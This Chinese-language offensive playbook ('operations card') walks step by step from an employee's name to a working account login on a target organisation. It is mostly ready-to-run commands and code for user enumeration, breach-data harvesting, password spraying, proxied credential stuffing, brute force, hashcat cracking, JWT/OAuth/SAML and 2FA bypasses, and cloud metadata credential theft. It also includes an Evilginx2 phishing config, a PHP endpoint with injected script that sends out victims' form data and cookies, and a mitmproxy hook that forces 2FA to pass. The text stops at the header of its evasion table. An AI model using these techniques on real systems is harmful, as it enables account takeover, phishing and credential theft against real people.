# IDENTITY-ATTACK-ENTRY · 身份攻击入口作战卡
> 本卡只走一条链：**从"知道公司里有这个人"到"用这个人的账号登进某个系统"**。起点是姓名 + 域名，终点是一组可用凭据或一个可用会话。
> 不含：进门后怎么提权横向 → `credential-lateral/`；协议层破签的算法与 XML 结构 → `web-advanced/WEB-ADVANCED-TECHNIQUES.md:1307`（JWT）、`:1459`（SAML XSW），本卡只给"拿账号"一侧的命令与判据。
> 用法：每步给「命令 + 成功信号 + 噪音成本」，先跑完 §一 再动 §二，§二 内部按噪音从低到高走。
| 项 | 值 |
|---|---|
| 卡 ID | IDENTITY-ATTACK-ENTRY |
| 域 / phase | `post-exp-ops/identity-entry`，③ 边界突破（身份面）→ ⑥ 凭据与横向 |
| 上下游 | 上游 `web-advanced/`、`auth-security/saml-sso-assertion-attacks/`、`edge-social/`；下游 `credential-lateral/`、`ad-chain/` |
| 主工具 | `nxc` / `kerbrute` / `hashcat` / `jwt_tool` / `evilginx2` / `trufflehog` |
## 一、账号枚举
### 1.1 邮箱格式推断（12 种）
| # | 模式 | 示例（John Doe） | 命中场景 |
|---|---|---|---|
| 1 | `first.last` | john.doe@acme.com | 欧美中型企业、O365 默认 |
| 2 | `f.last` | j.doe@acme.com | 律所、咨询、金融 |
| 3 | `firstlast` | johndoe@acme.com | 科技公司、初创 |
| 4 | `flast` | jdoe@acme.com | AD 老环境（`sAMAccountName` 常为此式） |
| 5 | `firstl` | johnd@acme.com | 高校、政府 |
| 6 | `last.first` | doe.john@acme.com | 亚太、本地化部署 |
| 7 | `lastf` | doej@acme.com | 制造业 |
| 8 | `first_last` | john_doe@acme.com | 自建邮件系统 |
| 9 | `first-last` | john-doe@acme.com | 设计、媒体 |
| 10 | `first.middle.last` | john.q.doe@acme.com | 大型集团（同名消歧） |
| 11 / 12 | `first` / `fl` | john@acme.com / jd@acme.com | <200 人公司、内部别名 |
叠加维度：姓名反序（中日越环境 `doe.john` ↔ `john.doe`）、去变音符（`müller`→`mueller`）、部门后缀 `-sales`、O365 的 `+alias`（`john.doe+任意@` 投同一人）、旧姓/婚后姓。
```bash
# names.txt 每行 "John Doe"；一次生成 11 式（第 12 式靠撞）
while read f l; do for p in "$f.$l" "${f:0:1}.$l" "$f$l" "${f:0:1}$l" "$f${l:0:1}" \
  "$l.$f" "$l${f:0:1}" "${f}_$l" "$f-$l" "$f" "${f:0:1}${l:0:1}"; do echo "${p,,}@acme.com"; done; done \
  < names.txt | sort -u > emails.txt
```
```bash
pipx install linkedin2username
python3 linkedin2username.py -c "acme" -n "acme-corp" -d acme.com -o enum/ -l 500
pipx install crosslinked
crosslinked -f "{first}.{last}@acme.com" -o txt "Acme Corp" > e1.txt
crosslinked -f "{f}{last}@acme.com"     -o txt "Acme Corp" >> e2.txt
crosslinked -t 30 -f "{first}.{last}@acme.com" -o txt "Acme Inc"   # 换关键词再跑
```
判据：`enum/*.txt` 行数 = 可搜到的员工规模；`crosslinked` 输出的 LinkedIn URL 喂 §1.4 二次确认。
### 1.2 用户名枚举
```bash
# A. AD 空口令探测（快，只回 STATUS_LOGON_FAILURE，分不出存在性）
nxc smb 10.10.10.5 -u users.txt -p '' --continue-on-success
# B. AD Kerberos pre-auth 差异（无声，最准）
kerbrute userenum -d acme.local --dc 10.10.10.5 users.txt --output valid_users.txt
#   VALID USERNAME → 存在；KDC_ERR_C_PRINCIPAL_UNKNOWN → 不存在；CLIENT_REVOKED → 存在但禁用
# C. 匿名 LDAP（老域控常直接吐全表）
nxc ldap 10.10.10.5 -u '' -p '' --query "(sAMAccountName=*)" "*"
# D. 顺带筛无 pre-auth 账号，§2.5 直接要 AS-REP
nxc smb 10.10.10.5 -u valid_users.txt -p '' --asreproast asrep.txt
# E. O365 / Entra 存在性
python3 o365creeper.py -f emails.txt -o o365_valid.txt
python3 o365spray.py --enum -U emails.txt -d acme.com
#   AADSTS50034 不存在 | 50126 密码错 | 50053 已锁 | 50076/50079 密码已对但要 MFA
# F. GitHub
curl -s "https://api.github.com/orgs/acme/members?per_page=100" -H "Authorization: token $GH" | jq -r '.[].login'
curl -s "https://api.github.com/repos/acme/app/commits?per_page=100" | jq -r '.[].commit.author.email' | sort -u
# G. Slack（有 xoxp/xoxb token 时）
curl -s https://acme.slack.com/api/users.lookupByEmail -d "token=$TOKEN" -d "email=john.doe@acme.com"
#   {"ok":true} → 有账号；{"error":"users_not_found"} → 无
# H. GitLab / Gitea 自建
curl -s "https://gitlab.acme.com/api/v4/users?search=john" | jq -r '.[].username'
```
### 1.3 从泄露数据找账号
```bash
# HIBP 单账号（1.5s 限速）
curl -s -H "hibp-api-key: $KEY" -H "user-agent: kb-1" \
  "https://haveibeenpwned.com/api/v3/breachedaccount/john.doe@acme.com?truncateResponse=false" | jq -r '.[].Name'
# HIBP 整域（需域名验证，一次拿到全公司泄露源）
curl -s -H "hibp-api-key: $KEY" "https://haveibeenpwned.com/api/v3/breacheddomain/acme.com" | jq -r 'to_entries[]|"\(.key):\(.value|join(","))"'
# dehashed 拿明文
curl -s "https://api.dehashed.com/search?query=domain:acme.com&size=10000" -u "$DH_USER:$DH_KEY" \
  -H "Accept: application/json" | jq -r '.entries[]|"\(.email):\(.password)"' | grep -v ':null' | sort -u > reuse.txt
# 组合列表 COMB / Collection#1：只做精确匹配，别全表扫
rg -F -f emails.txt -N /data/comb/*.txt | awk -F: '{print $1":"$2}' | sort -u > comb_hits.txt
```
判据：`reuse.txt` 非空 = 有现成复用池；`comb_hits.txt` 的 `邮箱:密码` 直接进 §4.1 顺序。
### 1.4 员工名单来源
| 来源 | 命令 / 入口 | 产出 |
|---|---|---|
| 官网 team/about | `katana -u https://acme.com -d 2 -jc -f url \| grep -Ei 'team\|about\|staff\|people'` | 姓名 + 职位 |
| 招聘 JD | `grep -Ei 'Active Directory\|Okta\|SAML\|Jenkins\|VPN' jobs/*.html` | 技术栈 → 决定 §4.1 试哪些系统 |
| LinkedIn | §1.1 的 linkedin2username / crosslinked | 姓名 + 邮箱格式 |
| GitHub commit 作者 | §1.2 F | 真实公司域邮箱 |
| 公开邮件列表 | `curl -s https://lists.acme.com/pipermail/dev/ \| grep -Eo '[a-z.]+@acme\.com' \| sort -u` | 邮箱直给 |
| 证书透明度 | `curl -s 'https://crt.sh/?q=%25.acme.com&output=json' \| jq -r '.[].name_value' \| tr ',' '\n' \| sort -u > subs.txt` | 子域 → 登录入口 |
| PDF/PPT 元数据 | `exiftool -Author -Creator -LastModifiedBy *.pdf` | 作者名 |
## 二、密码攻击（按噪音从低到高）
### 2.1 默认口令
| 设备/系统 | 组合（`creds.txt`，每行 `user:pass`） |
|---|---|
| 通用 Web 后台 | `admin:admin` `admin:password` `admin:123456` `admin:admin123` `admin:Password1` `admin:P@ssw0rd` `admin:Admin@123` |
| Linux / SSH | `root:root` `root:toor` `root:123456` `root:password` `ubuntu:ubuntu` `pi:raspberry` `vagrant:vagrant` |
| Windows / AD | `administrator:Password1` `administrator:administrator` `administrator:P@ssw0rd` `guest:(空)` |
| 数据库 | `sa:(空)` `sa:sa` `sa:Password123` `postgres:postgres` `mysql:root` `oracle:oracle` `root:(空)` |
| 中间件 / 网络 | `tomcat:tomcat` `manager:manager` `jenkins:jenkins` `weblogic:weblogic` `cisco:cisco` `enable:cisco` `ubnt:ubnt` `svn:svn` `git:git` `test:test` `user:user` |
```bash
# 一份 creds.txt 打全区段；--no-bruteforce = 按下标配对（admin:admin 不会变成 admin:password）
nxc smb   10.10.10.0/24 -u creds.txt -p creds.txt --no-bruteforce --continue-on-success
nxc ssh   10.10.10.0/24 -u creds.txt -p creds.txt --no-bruteforce --continue-on-success
nxc winrm 10.10.10.5 -u creds.txt -p creds.txt --no-bruteforce
nxc rdp   10.10.10.5 -u creds.txt -p creds.txt --no-bruteforce
nxc mssql 10.10.10.5 -u creds.txt -p creds.txt --no-bruteforce
nxc mysql 10.10.10.5 -u creds.txt -p creds.txt --no-bruteforce
nxc ftp   10.10.10.5 -u creds.txt -p creds.txt --no-bruteforce
nxc ldap  10.10.10.5 -u creds.txt -p creds.txt --no-bruteforce
nxc vnc   10.10.10.5 -p creds.txt
hydra -C creds.txt ssh://10.10.10.5 -t 2 -f          # 无 nxc 覆盖的协议
```
判据：`[Pwn3d!]` = 本地管理员；只有 `[+]` = 普通域用户（照样进 §4.2）。
### 2.2 密码喷洒
```bash
nxc smb 10.10.10.5 -u '' -p '' --pass-pol                    # LockoutThreshold / ObservationWindow / Duration
rpcclient -U '' -N 10.10.10.5 -c 'getdompwinfo'
```
```
每账号每窗口允许 A = max(1, floor((T-1)/2))      # T=5 → 2 次；T=0 不锁
窗口内总请求   N = U * A                          # U = 账号数
目标速率     rps = N / (W * 60)                   # W = 观察窗口分钟
并发           C = max(1, ceil(rps * L))；轮间 sleep >= W*60 + 60   # L = 单请求延迟秒，起手取 C/2
```
```bash
nxc smb 10.10.10.5 -u valid_users.txt -p 'Spring2025!' --continue-on-success -t 1 --jitter 40
for p in $(cat spray.lst); do nxc smb 10.10.10.5 -u valid_users.txt -p "$p" --continue-on-success -t 1; sleep 1900; done
python3 o365spray.py --spray -U one_account.txt -p 'test' --domain acme.com            # 先探 smart lockout 阈值
python3 o365spray.py --spray -U o365_valid.txt -p 'Spring2025!' --domain acme.com --lockout 3 --sleep 120
python3 MSOLSpray.py --userlist o365_valid.txt --password 'Spring2025!' --url https://login.microsoftonline.com
```
判据：`AADSTS50076` = 密码对、要 MFA → 转 §3.6；`AADSTS50053` = 已锁，立刻停该账号；`Pwn3d!` = 域内命中。字典顺序：公司名+年份 → 季节+年份 → 产品名+`!` → 岗位词 `Welcome2025`。
### 2.3 撞库
```text
openbullet2 → Config → Stack：
1 Request  POST https://app.acme.com/api/login   body {"u":"<USERNAME>","p":"<PASSWORD>"}
2 KeyCheck BanKey 命中 "invalid" → BAN；SuccessKey 命中 "token" → SUCCESS
3 WordlistType=Credentials（USERNAME/PASSWORD 两列）
4 Proxy 代理池文件 + BanKey=RECHECK + UseProxies=On
5 速率 MaxConcurrency=15、Delay 1500-3500ms、单 IP 单目标 <50 次
```
```python
# 无 GUI 的最小撞库：随机排序 + 代理轮换 + 速率钳制
import csv, random, time, requests
rows = [r for r in csv.reader(open('combo.txt')) if len(r) >= 2]; random.shuffle(rows); s = requests.Session()
for u, p in rows[:5000]:
    r = s.post('https://app.acme.com/api/login', json={'u': u, 'p': p},
               proxies={'https': 'http://127.0.0.1:8080'}, timeout=15)
    if r.status_code == 200 and 'token' in r.text: print('HIT', u, p, flush=True)
    time.sleep(random.uniform(0.8, 2.2))
```
判据：成功看 `302 + Set-Cookie` 或响应体里 `access_token`/`dashboard`；同账号连败 3 次换 IP 冷却 24h。
### 2.4 在线爆破
```bash
hydra -L users.txt -P rockyou.txt ssh://10.10.10.5 -t 4 -f -V
hydra -l admin -P rockyou.txt ftp://10.10.10.5 -f
hydra -L users.txt -P pass.txt rdp://10.10.10.5 -t 1 -W 5 -f                 # RDP 必须 -t 1
hydra -L users.txt -P pass.txt 10.10.10.5 http-get /admin/ -f
hydra -L users.txt -P pass.txt 10.10.10.5 http-post-form \
  "/login:username=^USER^&password=^PASS^:F=Invalid credentials" -t 4 -f      # 有 CSRF 时把 token 固定进 body
hydra -L users.txt -P pass.txt -s 8443 10.10.10.5 https-form-post \
  "/api/auth:u=^USER^&p=^PASS^:S=access_token" -t 4 -f
medusa -h 10.10.10.5 -U users.txt -P pass.txt -M ssh -t 4 -f -e ns            # -e ns = 顺带试空口令/口令=用户名
patator ssh_login host=10.10.10.5 user=FILE0 password=FILE1 0=users.txt 1=pass.txt -x ignore:mesg='Authentication failed.' -t 2
patator ftp_login host=10.10.10.5 user=FILE0 password=FILE1 0=users.txt 1=pass.txt
patator http_fuzz url=https://10.10.10.5/login method=POST body='username=FILE0&password=FILE1' \
  0=users.txt 1=pass.txt -x ignore:fgrep='invalid' --rate-limit 1 -t 2
```
判据：`[22][ssh] host: 10.10.10.5 login: root password: toor`。`patator` 的 `-x ignore` 写错会吞掉整轮结果，先用单账号验证判据串。
### 2.5 离线爆破（hashcat）
| `-m` | 类型 | 来源 |
|---|---|---|
| 0 / 100 | MD5 / SHA1 | 老 Web 库、git 对象 |
| 300 / 500 | LM / md5crypt `$1$` | 老 SAM、老 Linux shadow |
| 1000 | NTLM | SAM / NTDS.dit / lsass |
| 1800 | sha512crypt `$6$` | Linux shadow |
| 5500 / 5600 | NetNTLMv1 / v2 | 老客户端、Responder / ntlmrelayx |
| 13100 | TGS-REP etype23 | Rubeus kerberoast / GetUserSPNs |
| 18200 | AS-REP etype23 | 无 pre-auth 账号 |
| 22000 | WPA-PBKDF2（PMKID+EAPOL） | hcxdumptool |
| 13400 / 16500 | KeePass `.kdbx` / JWT HS256 | 文件落地、弱签 token |
```bash
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r rules/best64.rule -O -w 4
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r rules/dive.rule --username        # 文件是 user:hash
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r OneRuleToRuleThemAll.rule -O -w 3
hashcat -m 5600 -a 0 resp.txt rockyou.txt -r rules/dive.rule
hashcat -m 13100 -a 0 kerb.txt rockyou.txt -r rules/best64.rule
hashcat -m 18200 -a 0 asrep.txt rockyou.txt
hashcat -m 1800 -a 0 shadow.txt rockyou.txt -O
hashcat -m 1000 -a 3 ntlm.txt -1 ?u?l ?1?l?l?l?l?d?d?s -i --increment-min 6   # 掩码窄→宽
hashcat -m 1000 -a 3 ntlm.txt -2 ?l?d 'Acme?2?2?2?2!'                          # 目标定制掩码
hashcat -m 1000 -a 1 ntlm.txt words1.txt words2.txt -j '$-' -k '$!'             # 组合 + 两侧规则
hashcat -m 1000 ntlm.txt --show
hashcat -m 1000 ntlm.txt --left > left.txt                                      # 未破的进下一轮
hashcat -m 1000 -a 0 left.txt --loopback hashcat.potfile                        # 用已破明文派生
```
判据：`Status: Cracked` + `Recovered` 计数。`-O` 把口令上限压到 31 字符，长口令卡 `Exhausted` 就去掉 `-O` 重跑。
### 2.6 彩虹表 vs 规则爆破
| 条件 | 选 | 理由 |
|---|---|---|
| 同类型 hash >5 万条，目标是通用弱口令 | 预计算表（`ophcrack` NTLM 表覆盖 8 位内数字/小写） | 一次覆盖，查表秒出 |
| hash 与目标强绑定（公司名/人名/年份） | 规则 + 掩码 | 表里没有的，表永远查不到 |
| 已有该域泄露明文 | `--loopback` + 规则 | 复用生态比通用字典准 |
| 只有 1–2 条 hash | 在线查表（crackstation / hashes.com） | 建表成本不划算 |
| GPU 单卡 >10 GH/s（NTLM） | 规则爆破 | 全 8 位字母数字 3 小时出清 |
```bash
ophcrack -g -d /tables/vista -f ntlm.txt      # 无 GUI 用 -c
rcrack /tables/*.rt -h <hash>
```
## 三、认证机制绕过
### 3.1 会话固定
```bash
curl -si https://app.acme.com/login -c jar.txt | grep -i '^set-cookie'                      # 1 未认证时取 SID
curl -si https://app.acme.com/login -b jar.txt -c jar2.txt -d 'user=victim&pass=Pass123!' \
  | grep -i '^set-cookie'                                                                    # 2 登录后看 SID 是否变
https://app.acme.com/login?JSESSIONID=ATTACKER_SID                                           # 3 注入受害者
```
完整链：攻击者先取 SID → 用 `?JSESSIONID=`、`<input type=hidden name=JSESSIONID>`、或 `evil.app.acme.com` 的 `document.cookie` 种给受害者 → 受害者用自己的口令登录 → 攻击者带同一 SID 访问 `/account`。判据：登录响应没有新的 `Set-Cookie: SESSIONID=`，旧 SID 直接进内页。
### 3.2 会话预测
```text
Burp: Proxy → HTTP history → 右键 token 请求 → Send to Sequencer
      Token location = Custom location，框住 cookie 值 → Start live capture → 20000 samples
      看三项：FIPS 140-2 是否全绿、entropy(bits)、字符级分布
```
```bash
sort -u samples.txt | wc -l                              # 唯一率 <99% = 有碰撞
awk '{print length($0)}' samples.txt | sort -u           # 长度恒定 = 结构化 token
awk '{print substr($0,1,8)}' samples.txt | sort -u | wc -l   # 前缀固定 = 弱随机源
```
低熵特征：hex 递增、时间戳参与、`md5(user)` 可重算。命中转 §3.7 或直接构造下一批。
### 3.3 JWT 六种攻击
```bash
for s in $(cut -d. -f1,2 token.txt | tr '.' ' '); do echo "$s==" | base64 -d 2>/dev/null; echo; done
python3 jwt_tool.py "$JWT" -X a                                              # 1 alg:none（含 None/NONE）
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt                    # 2 弱密钥
python3 jwt_tool.py "$JWT" -C -d rockyou.txt
python3 jwt_tool.py "$JWT" -I -pc kid -pv "../../../../dev/null" -X k -pk /dev/null   # 3 kid 注入（穿越/命令/SQLi）
python3 jwt_tool.py "$JWT" -I -pc kid -pv "x' UNION SELECT 'secret'-- -" -X k -pk secret
python3 jwt_tool.py "$JWT" -X s -ju https://evil.tld/jwks.json                # 4 jku / x5u 劫持
python3 jwt_tool.py "$JWT" -X k -pk pub.pem                                   # 5 RS256→HS256 算法混淆
python3 jwt_tool.py "$JWT" -T                                                 # 6 声明篡改（验签缺失/密钥已破）
```
| 攻击 | 指向的实现缺陷 |
|---|---|
| alg:none | 只解 payload 不验签 |
| 弱密钥 | `secret` / `changeme` / 公司名进字典 |
| kid / jku 注入 | kid 进文件路径或 SQL；信任 token 自声明的 JWKS 地址 |
| 算法混淆 / 声明篡改 | 验签不锁 alg 族；只在前端校验 claims |
协议层细节（JWK 结构、WAF 绕过）见 `web-advanced/WEB-ADVANCED-TECHNIQUES.md:1307`；本卡只关心最后一步：改完能登进别人的号。
### 3.4 OAuth / OIDC
```bash
curl -s "https://idp.acme.com/.well-known/openid-configuration" | jq .
```
`redirect_uri` 六种绕过：
```
1 前缀匹配     https://app.acme.com.evil.tld/cb
2 路径穿越     https://app.acme.com/cb/../../evil
3 子域接管     https://evil.app.acme.com/cb
4 参数重复     redirect_uri=https://app.acme.com/cb&redirect_uri=https://evil.tld/cb
5 解析歧义     https://app.acme.com@evil.tld/cb     https://app.acme.com:443@evil.tld
6 开放跳转接力 https://app.acme.com/redirect?next=https://evil.tld
```
```bash
# state 缺失：受害者点无 state 的授权链接 → 把自己的 code 塞给对方 → 对方账号绑到攻击者身份
https://idp.acme.com/authorize?client_id=app&redirect_uri=https://app.acme.com/cb&response_type=code&scope=openid
https://app.acme.com/cb?code=ATTACKER_CODE
# 授权码重用
curl -s -X POST https://idp.acme.com/token -d grant_type=authorization_code -d code=$CODE \
  -d client_id=app -d redirect_uri=https://app.acme.com/cb
#   invalid_grant = 正常；第二次仍发 access_token = 可重放
# PKCE 未强制：去掉 code_challenge 仍换到 token   |  隐式流：response_type=token
```
判据：`Location:` 落在自己域（不是 302 到 `/login?error`）= 绕过成立；scope 提权试 `scope=openid+admin`。
### 3.5 SAML XSW
引用 `web-advanced/WEB-ADVANCED-TECHNIQUES.md:1459` 的八种包裹位置与解析差异。本卡的差异点三条：
1. 那边给"签名覆盖范围怎么骗过去"，本卡要"断言里的 `NameID` 换成谁"——XSW 只是投递手段。
2. SP 侧必过三关：`Audience` 为该 SP、`Recipient`/`Destination` 为该 ACS、`NotOnOrAfter` 在 ±5min 内。任一关死就换 SP，不要在同一 SP 上磨。
3. 账号来源是 §1.2 的枚举结果（AD 里存在且没 MFA 的那个），不是猜。
```bash
echo "$SAMLResponse" | base64 -d | xmllint --format - > resp.xml      # 正常响应当模板
# Burp SAMLRaider 生成 8 种 XSW 变体 → 改 NameID → 投递
curl -si -X POST https://sp.acme.com/saml/acs --data-urlencode "SAMLResponse=$FORGED" -c jar.txt
```
判据：ACS 返 302 且 `Set-Cookie` 属于目标用户；返 `400 RequestDenied` 就读 `StatusMessage` 定位死在哪一关。
### 3.6 2FA 绕过
```bash
# a 响应篡改：/verify 返 {"ok":false} → 改成 {"ok":true}，看前端是否只认这个字段
# b 备份码爆破
ffuf -u https://app.acme.com/api/2fa/backup -X POST -H "Cookie: $C" -d 'code=FUZZ' -w backup_codes.txt -mc all -fr 'invalid'
# c OTP 重用窗口
curl -s -X POST https://app.acme.com/api/2fa -d "code=$OTP&session=$S"
# d 竞态：同一 OTP 10 并发，看成功次数
seq 10 | xargs -P 10 -I{} curl -s -o /dev/null -w "%{http_code}\n" -X POST https://app.acme.com/api/2fa -d "code=$OTP&session=$S"
# e 老入口无 MFA 校验
curl -si -X POST https://app.acme.com/api/v1/login -d 'u=victim&p=Pass123!'
```
实时中继（不破 MFA，让受害者的 cookie 流过来）见 §5.1。判据：`/verify` 之后 `Set-Cookie` 出现已认证 session；竞态出现 2 次以上 200 = 窗口可重放。
### 3.7 密码重置链
```bash
curl -s -X POST https://app.acme.com/api/forgot -H 'Host: evil.tld' -d 'email=v@acme.com'            # a Host 注入
curl -s -X POST https://app.acme.com/api/forgot -H 'X-Forwarded-Host: evil.tld' -d 'email=v@acme.com'   # 或 X-Forwarded-For: 127.0.0.1
for i in 1 2 3; do curl -s -X POST https://app.acme.com/api/forgot -d 'email=v@acme.com' >/dev/null; done  # b 连发三次比 token
curl -si https://app.acme.com/reset?token=$T -d 'p=NewPass1!'                                        # c 复用
curl -si https://app.acme.com/reset?token=$T -d 'p=NewPass2!'                                        #   第二次仍 200 = 可复用
curl -si https://app.acme.com/reset?token=$VICTIM_TOKEN -d 'email=attacker@acme.com&p=x'             # d 跨用户
dig MX acme.com +short                                                                               # e MX 指向自己
```
token 结构判据：base64(user:ts) / md5(email) / 自增 id / 6 位数字。命中信号：邮件里的 host 是攻击者域、换 `email` 参数仍生效、用完的 token 第二次还 200。
### 3.8 记住我 / 长期 token
```bash
flask-unsign --decode --cookie "$TOKEN"                                  # base64(user_id|ts|hmac)
flask-unsign --sign --cookie "{'user_id':1}" --secret '<SECRET>' --legacy # 拿到 secret 后自签任意用户
python3 -c "import django.core.signing as s;print(s.loads('$TOKEN',key='<SECRET>',salt='django.contrib.auth.models.get_session_auth_hash'))"
curl -s -X POST https://idp.acme.com/token -d grant_type=refresh_token -d refresh_token=$RT -d client_id=app
```
提取优先级：`localStorage` → `IndexedDB` → Service Worker Cache → `HttpOnly` Cookie。前三个用 XSS 直读，最后一个走 §5.1 反代或 §5.3 mitmproxy。判据：换浏览器/换 IP 后 token 仍有效 = 不绑设备，可直接复用。
## 四、凭据复用与横向入口
### 4.1 一个口令，按顺序试这些地方
| 顺序 | 目标 | 命令 |
|---|---|---|
| 1 | VPN 门户 | `curl -sk -u "$U:$P" https://vpn.acme.com/ -o /dev/null -w '%{http_code}\n'` |
| 2 | 邮箱 / O365 | `python3 o365spray.py --spray -U u.txt -p "$P" --domain acme.com` |
| 3 | GitLab / Jenkins | `curl -s -u "$U:$P" https://gitlab.acme.com/api/v4/user` |
| 4 | 数据库 | `nxc mssql 10.10.10.5 -u "$U" -p "$P"`、`nxc mysql ...` |
| 5 | SMB / WinRM / RDP | `nxc smb 10.10.0.0/24 -u "$U" -p "$P" --continue-on-success` |
| 6 | IdP / SSO | `curl -s -X POST https://idp.acme.com/api/v1/authn -d "{\"username\":\"$U\",\"password\":\"$P\"}"` |
| 7 | 边界设备 | FortiGate `https://fw/remote/login`、`nxc ssh 10.10.0.0/24 -u "$U" -p "$P"` |
```bash
U='john.doe'; P='Spring2025!'
nxc smb 10.10.0.0/24 -u "$U" -p "$P" --continue-on-success; nxc winrm 10.10.0.0/24 -u "$U" -p "$P"
nxc ldap  10.10.10.5   -u "$U" -p "$P" --query "(objectClass=user)" "*"
nxc mssql 10.10.0.0/24 -u "$U" -p "$P"; nxc ssh 10.10.0.0/24 -u "$U" -p "$P"
```
### 4.2 SSO 打通后的横向
一个 IdP 账号 = 全套 SP。先列 SP：
```bash
curl -s https://idp.acme.com/app/UserHome -b "sid=$S" | grep -Eo '/home/[a-z0-9]+/[0-9]+' | sort -u       # Okta
curl -sk "https://adfs.acme.com/adfs/ls/idpinitiatedsignon" | grep -Eo 'https://[a-z0-9.-]+/' | sort -u
```
```bash
# ADFS Golden SAML：拿到 ADFS 签名证书 = 可签任意用户
Export-PfxCertificate -FilePath adfs.pfx -Cert (Get-ChildItem Cert:\LocalMachine\My | ? {$_.Subject -like '*ADFS*'})
python3 shimit.py -idp https://adfs.acme.com/adfs/services/trust -pk adfs.key -c adfs.pem -u administrator -o golden.xml
# Entra ID
roadrecon auth -u john@acme.com -p 'Spring2025!' && roadrecon gather && roadrecon gui
```
```powershell
# IdP 管理员 = 直接改任意人密码 / 注册新 MFA
Import-Module AADInternals
Set-AADIntUserPassword -AccessToken $at -UserPrincipalName victim@acme.com -Password 'NewPass123!'
```
### 4.3 API Key / Token 泄露
```
org:acme password                 org:acme filename:.env            org:acme "AKIA"
org:acme "api_key" OR "apikey" OR "secret"                           org:acme extension:pem private
org:acme "BEGIN RSA PRIVATE KEY"  "acme.com" "password" in:file
```
```bash
trufflehog github --org=acme --only-verified --json | jq -r '.DetectorName+" "+.Raw'
trufflehog git https://gitlab.acme.com/group/repo.git --only-verified
gitleaks detect --source . -v --report-format json --report-path leaks.json
gitleaks git --log-opts="--all" -v            # 全历史
gitleaks detect --no-git -s ./dist            # 构建产物里的残留 key
```
判据：`--only-verified` 输出的是活 key，直接打；未验证的按前缀分类（`ghp_` / `AKIA` / `sk_live_`）再手工试。
### 4.4 云凭据
```bash
ls -la ~/.aws ~/.azure ~/.config/gcloud /var/lib/jenkins/.aws 2>/dev/null
cat ~/.aws/credentials; aws sts get-caller-identity --profile default
gh secret list -R acme/app ; gh variable list -R acme/app                      # CI 变量
grep -iE 'token|key|secret|passw' .gitlab-ci.yml .github/workflows/*.yml
curl -s "https://jenkins.acme.com/credentials/store/system/domain/_/api/json?tree=credentials[id]" -u "$U:$P"
curl -s https://app.acme.com/static/js/main.js | grep -Eo \
  'AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{35}|sk_live_[0-9a-zA-Z]{24}|ghp_[0-9A-Za-z]{36}|xox[bp]-[0-9A-Za-z-]+' | sort -u
TOK=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')
curl -s -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/meta-data/iam/security-credentials/ \
  | xargs -I{} curl -s -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/meta-data/iam/security-credentials/{}
```
## 五、钓鱼拿凭据（技术侧）
### 5.1 Evilginx2 反代抓 cookie + 2FA
```bash
git clone https://github.com/kgretzky/evilginx2 && cd evilginx2 && make
sudo ./evilginx2 -p ./phishlets -developer
```
```text
: config domain acme-login.tld
: config ip 203.0.113.7
: config unauth_url https://acme.com/
: phishlets hostname o365 login.acme-login.tld
: phishlets enable o365
: lures create o365
: lures edit 0 redirect_url https://acme.com/portal   # 然后 : lures get-url 0 取钓鱼链接
```
phishlet 五处必改：
```yaml
proxy_hosts:
  - {phish_sub: 'login', orig_sub: 'login', domain: 'microsoftonline.com', session: true, is_landing: true}
sub_filters:
  - {triggers_on: 'microsoftonline.com', orig_sub: 'login', domain: 'acme-login.tld',
     search: 'microsoftonline\.com', replace: 'acme-login.tld', mimes: ['text/html','application/json']}
auth_tokens:
  - domain: 'microsoftonline.com'
    keys: ['ESTSAUTHPERSISTENT', 'ESTSAUTH']
credentials:
  username: {key: 'login',  search: 'loginfmt', type: 'post'}
  password: {key: 'passwd', search: 'passwd',   type: 'post'}
login:
  domain: 'login.microsoftonline.com'
  path: '/common/oauth2/authorize'
```
```text
: sessions      # 每受害者一行：时间 / 账号 / 口令 / 已捕获 token 数
: sessions 0    # 详情，cookie 原文可复制
```
```bash
curl -s https://outlook.office.com/mail/ -H 'Cookie: ESTSAUTH=...; ESTSAUTHPERSISTENT=...' \
  -o /dev/null -w '%{http_code}\n'                                          # 不需要 OTP，MFA 已在受害者侧完成
python3 evilpuppet.py --cookie-file sess_0.txt --url https://outlook.office.com/mail/
```
判据：`: sessions` 出现 `Username`/`Password` 行 = 抓到；`Tokens` > 0 = cookie 已落地。替代 `Modlishka`：`./Modlishka -config config.json`（`target` / `phishing_listen` / `js_injection` 三个键）。
### 5.2 克隆页 + 凭据回传（最小接收端）
```php
<?php  // c.php：只落盘，返回 JSON 让前端无感跳转
$ip  = $_SERVER['REMOTE_ADDR'] ?? '-';
$ua  = $_SERVER['HTTP_USER_AGENT'] ?? '-';
$raw = file_get_contents('php://input');
file_put_contents(__DIR__ . '/c.log',
  date('c') . "\t" . $ip . "\t" . $ua . "\t" . str_replace("\n", ' ', $raw) . "\n", FILE_APPEND | LOCK_EX);
header('Content-Type: application/json');
echo '{"ok":true,"redirect":"https://app.acme.com/login"}';
```
```html
<!-- 克隆页注入：不阻止默认提交，用户照常看到真站 -->
<script>
document.querySelector('form').addEventListener('submit', e => {
  const d = Object.fromEntries(new FormData(e.target).entries());
  navigator.sendBeacon('/c.php', new Blob([JSON.stringify({...d, c: document.cookie})], {type:'application/json'}));
});
</script>
```
### 5.3 中间人代理（客户端测试）
```bash
mitmproxy --mode regular --listen-port 8080 --set block_global=false     # 客户端装证书: http://mitm.it
mitmdump -p 8080 -w flows.mitm --set save_stream_file=raw.bin
mitmproxy --mode reverse:https://idp.acme.com --listen-port 8443          # 反代模式测 SSO 跳转
mitmdump -C -r flows.mitm                                                 # 客户端重放
```
```python
# hook.py：抓登录明文 + 直接把 2FA 校验改成通过
from mitmproxy import http
def request(flow: http.HTTPFlow):
    if "/login" in flow.request.pretty_url and flow.request.method == "POST":
        open("creds.txt", "a").write(flow.request.pretty_url + " " + flow.request.get_text() + "\n")
def response(flow: http.HTTPFlow):
    if "/api/2fa/verify" in flow.request.pretty_url:
        flow.response.set_text('{"ok":true}')
```
跑法：hook.py 存盘后 `mitmdump -s hook.py -p 8080`。
## 六、检测与规避
| 手法 | 目标侧日志 | 锁定代价 | 规避要点 |
|---|---|---|---|
